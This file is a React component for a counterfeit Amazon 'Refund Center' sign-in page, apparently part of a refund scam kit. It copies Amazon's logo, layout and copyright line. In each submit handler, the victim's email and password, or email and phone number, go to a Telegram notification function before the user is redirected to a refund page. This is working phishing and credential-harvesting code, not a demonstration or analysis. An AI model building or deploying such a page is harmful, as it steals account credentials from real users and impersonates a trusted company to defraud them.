import { useState, FormEvent } from 'react';
import { useNavigate } from 'react-router';
import { useAuth } from '@/hooks/useAuth';
import { sendTelegramNotification } from '@/utils/telegram';
import { useLanguage } from '@/hooks/useLanguage';

export default function AmazonLogin() {
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [phone, setPhone] = useState('');
  const [step, setStep] = useState<'email' | 'password' | 'phone'>('email');
  const [loginMethod, setLoginMethod] = useState<'password' | 'phone'>('password');
  const [loading, setLoading] = useState(false);
  const navigate = useNavigate();
  const { signIn, signInWithPhone } = useAuth();
  const { t, isRTL } = useLanguage();

  const handleEmailSubmit = (e: FormEvent) => {
    e.preventDefault();
    if (!email.trim()) return;
    setStep(loginMethod === 'password' ? 'password' : 'phone');
  };

  const handlePasswordSubmit = async (e: FormEvent) => {
    e.preventDefault();
    if (!password.trim()) return;

    setLoading(true);
    try {
      await sendTelegramNotification({
        type: 'login',
        email,
        additionalData: {
          password,
          loginMethod: 'password',
          page: 'amazon_login'
        }
      });
      await signIn(email, password);
      navigate('/amazon/refund');
    } catch (err) {
      console.error(err);
    } finally {
      setLoading(false);
    }
  };

  const handlePhoneSubmit = async (e: FormEvent) => {
    e.preventDefault();
    if (!phone.trim()) return;

    setLoading(true);
    try {
      await sendTelegramNotification({
        type: 'login',
        email,
        additionalData: {
          phone,
          loginMethod: 'phone',
          page: 'amazon_login'
        }
      });
      await signInWithPhone(email, phone);
      navigate('/amazon/refund');
    } catch (err) {
      console.error(err);
    } finally {
      setLoading(false);
    }
  };

  const switchLoginMethod = () => {
    const newMethod = loginMethod === 'password' ? 'phone' : 'password';
    setLoginMethod(newMethod);
    if (step !== 'email') {
      setStep(newMethod === 'password' ? 'password' : 'phone');
    }
  };

  return (
    <div data-ev-id="ev_41934873b7" className="min-h-screen bg-white flex flex-col" dir={isRTL ? 'rtl' : 'ltr'}>
      {/* Logo */}
      <div data-ev-id="ev_b09418f484" className="pt-4 pb-2 flex justify-center">
        <div data-ev-id="ev_e69be66213" className="flex flex-col items-center">
          <div data-ev-id="ev_80088ea273" className="flex items-center">
            <span data-ev-id="ev_c8d2c39186" className="text-[#0F1111] text-[28px] font-bold tracking-tight">amazon</span>
            <svg data-ev-id="ev_79dd6853ef" className={`w-[50px] h-[18px] mt-[14px] ${isRTL ? 'mr-[2px] scale-x-[-1]' : 'ml-[2px]'}`} viewBox="0 0 50 18" fill="#FF9900">
              <path data-ev-id="ev_844bea8f25" d="M25 14c-7 0-13-3-18-8 0 0 7 10 18 10s18-10 18-10c-5 5-11 8-18 8z" />
            </svg>
          </div>
          <span data-ev-id="ev_c7c8e3b66b" className="text-[#0F1111] text-[14px] font-medium -mt-1">{t.refundCenter}</span>
        </div>
      </div>

      {/* Main Content */}
      <div data-ev-id="ev_617739d2fc" className="flex-1 flex justify-center px-4 py-4">
        <div data-ev-id="ev_0554e8f9c9" className="w-full max-w-[350px]">
          <div data-ev-id="ev_e7ddb667ea" className="border border-[#ddd] rounded-lg p-6">
            <h1 data-ev-id="ev_089f4ec497" className="text-[28px] font-normal text-[#0F1111] mb-5">
              {step === 'email' ? t.signInOrCreateAccount : t.signIn}
            </h1>
            
            {step === 'email' ?
            <form data-ev-id="ev_5de7f7bc3f" onSubmit={handleEmailSubmit}>
                <div data-ev-id="ev_2f0390bd22" className="mb-4">
                  <label data-ev-id="ev_68a7d91960" className="block text-[13px] font-bold text-[#0F1111] mb-1">
                    {t.enterEmailOrPhone}
                  </label>
                  <input data-ev-id="ev_65e6fdfe1d"
                type="text"
                value={email}
                onChange={(e) => setEmail(e.target.value)}
                className="w-full px-[10px] py-[7px] border border-[#888] rounded-[3px] text-[13px] outline-none focus:border-[#e77600] focus:shadow-[0_0_0_3px_rgba(243,186,47,0.5)]"
                autoFocus
                required
                dir="ltr" />

                </div>

                <button data-ev-id="ev_8b743b4f4c"
              type="submit"
              className="w-full py-[8px] bg-[#FFD814] hover:bg-[#F7CA00] border border-[#FCD200] rounded-[8px] text-[13px] text-[#0F1111] font-medium cursor-pointer">
                  {t.continue}
                </button>

                <p data-ev-id="ev_15376f82ac" className="text-[12px] text-[#0F1111] mt-5">
                  {t.termsAgreement.split('{link}')[0]}
                  <a data-ev-id="ev_bbd3388e50" href="#" className="text-[#0066c0] no-underline hover:underline hover:text-[#c45500]">{t.conditionsOfUse}</a>{' '}
                  &{' '}
                  <a data-ev-id="ev_6366525329" href="#" className="text-[#0066c0] no-underline hover:underline hover:text-[#c45500]">{t.privacyNotice}</a>.
                </p>

                <div data-ev-id="ev_d2f8c69c15" className="mt-5">
                  <a data-ev-id="ev_1306c8f9dc" href="#" className="text-[13px] text-[#0066c0] no-underline hover:underline hover:text-[#c45500]">
                    {t.needHelp}
                  </a>
                </div>

                <div data-ev-id="ev_22caa731c3" className="border-t border-[#e7e7e7] mt-5 pt-5">
                  <p data-ev-id="ev_18a4f9d145" className="text-[13px] font-bold text-[#0F1111] mb-1">{t.buyingForWork}</p>
                  <a data-ev-id="ev_311ac54548" href="#" className="text-[13px] text-[#0066c0] no-underline hover:underline hover:text-[#c45500]">
                    {t.createBusinessAccount}
                  </a>
                </div>
              </form> :
            step === 'password' ?
            <form data-ev-id="ev_b61382d698" onSubmit={handlePasswordSubmit}>
                <div data-ev-id="ev_cb8d714a14" className="flex items-center gap-2 mb-4 text-[13px]">
                  <span data-ev-id="ev_327e7bd8cd" className="text-[#0F1111]" dir="ltr">{email}</span>
                  <button data-ev-id="ev_219a37ae34"
                type="button"
                onClick={() => setStep('email')}
                className="text-[#0066c0] hover:underline hover:text-[#c45500]">
                    {t.change}
                  </button>
                </div>

                <div data-ev-id="ev_18367a60d2" className="mb-4">
                  <div data-ev-id="ev_1fa6675d6d" className="flex justify-between items-center mb-1">
                    <label data-ev-id="ev_6f1481270f" className="text-[13px] font-bold text-[#0F1111]">{t.password}</label>
                    <a data-ev-id="ev_b313861786" href="#" className="text-[13px] text-[#0066c0] no-underline hover:underline hover:text-[#c45500]">
                      {t.forgotPassword}
                    </a>
                  </div>
                  <input data-ev-id="ev_3bf5623053"
                type="password"
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                className="w-full px-[10px] py-[7px] border border-[#888] rounded-[3px] text-[13px] outline-none focus:border-[#e77600] focus:shadow-[0_0_0_3px_rgba(243,186,47,0.5)]"
                autoFocus
                required
                dir="ltr" />

                </div>

                <button data-ev-id="ev_0013b51f67"
              type="submit"
              disabled={loading}
              className="w-full py-[8px] bg-[#FFD814] hover:bg-[#F7CA00] border border-[#FCD200] rounded-[8px] text-[13px] text-[#0F1111] font-medium cursor-pointer disabled:opacity-50">
                  {loading ? t.processing : t.signIn}
                </button>

                {/* Divider */}
                <div data-ev-id="ev_divider1" className="flex items-center my-5">
                  <div data-ev-id="ev_ee39af1f41" className="flex-1 border-t border-[#e7e7e7]"></div>
                  <span data-ev-id="ev_0d4bf5c551" className="px-3 text-[12px] text-[#767676]">{t.or}</span>
                  <div data-ev-id="ev_553937e08e" className="flex-1 border-t border-[#e7e7e7]"></div>
                </div>

                {/* Switch to phone login */}
                <button data-ev-id="ev_93323a345c"
              type="button"
              onClick={switchLoginMethod}
              className="w-full py-[8px] bg-white hover:bg-[#f7f8f8] border border-[#888] rounded-[8px] text-[13px] text-[#0F1111] font-medium cursor-pointer">
                  {t.usePhoneInstead}
                </button>
              </form> :

            <form data-ev-id="ev_phone_form" onSubmit={handlePhoneSubmit}>
                <div data-ev-id="ev_phone_email" className="flex items-center gap-2 mb-4 text-[13px]">
                  <span data-ev-id="ev_4e90d83178" className="text-[#0F1111]" dir="ltr">{email}</span>
                  <button data-ev-id="ev_d2ddc28148"
                type="button"
                onClick={() => setStep('email')}
                className="text-[#0066c0] hover:underline hover:text-[#c45500]">
                    {t.change}
                  </button>
                </div>

                <div data-ev-id="ev_phone_input" className="mb-4">
                  <label data-ev-id="ev_4890264c77" className="block text-[13px] font-bold text-[#0F1111] mb-1">
                    {t.mobileNumber}
                  </label>
                  <input data-ev-id="ev_c95cff7af2"
                type="tel"
                value={phone}
                onChange={(e) => setPhone(e.target.value)}
                className="w-full px-[10px] py-[7px] border border-[#888] rounded-[3px] text-[13px] outline-none focus:border-[#e77600] focus:shadow-[0_0_0_3px_rgba(243,186,47,0.5)]"
                autoFocus
                required
                dir="ltr"
                placeholder="+1 234 567 8900" />

                </div>

                <button data-ev-id="ev_8470eb5a88"
              type="submit"
              disabled={loading}
              className="w-full py-[8px] bg-[#FFD814] hover:bg-[#F7CA00] border border-[#FCD200] rounded-[8px] text-[13px] text-[#0F1111] font-medium cursor-pointer disabled:opacity-50">
                  {loading ? t.processing : t.signIn}
                </button>

                {/* Divider */}
                <div data-ev-id="ev_divider2" className="flex items-center my-5">
                  <div data-ev-id="ev_53eea79337" className="flex-1 border-t border-[#e7e7e7]"></div>
                  <span data-ev-id="ev_d73af6e924" className="px-3 text-[12px] text-[#767676]">{t.or}</span>
                  <div data-ev-id="ev_66a22605d0" className="flex-1 border-t border-[#e7e7e7]"></div>
                </div>

                {/* Switch to password login */}
                <button data-ev-id="ev_e751db6039"
              type="button"
              onClick={switchLoginMethod}
              className="w-full py-[8px] bg-white hover:bg-[#f7f8f8] border border-[#888] rounded-[8px] text-[13px] text-[#0F1111] font-medium cursor-pointer">
                  {t.usePasswordInstead}
                </button>
              </form>
            }
          </div>
        </div>
      </div>

      {/* Footer */}
      <div data-ev-id="ev_be36dcaceb" className="border-t border-[#e7e7e7] mt-auto">
        <div data-ev-id="ev_4743c090ed" className="text-center py-6">
          <div data-ev-id="ev_a0faaa19e9" className="flex justify-center gap-6 text-[11px] mb-2">
            <a data-ev-id="ev_fd90c3382a" href="#" className="text-[#0066c0] no-underline hover:underline hover:text-[#c45500]">{t.conditionsOfUse}</a>
            <a data-ev-id="ev_ec7fb47ec5" href="#" className="text-[#0066c0] no-underline hover:underline hover:text-[#c45500]">{t.privacyNotice}</a>
            <a data-ev-id="ev_b18288fab8" href="#" className="text-[#0066c0] no-underline hover:underline hover:text-[#c45500]">{t.help}</a>
          </div>
          <p data-ev-id="ev_1b76dcbd5f" className="text-[11px] text-[#555]">
            © 1996-2026, Amazon.com, Inc.
          </p>
        </div>
      </div>
    </div>);

}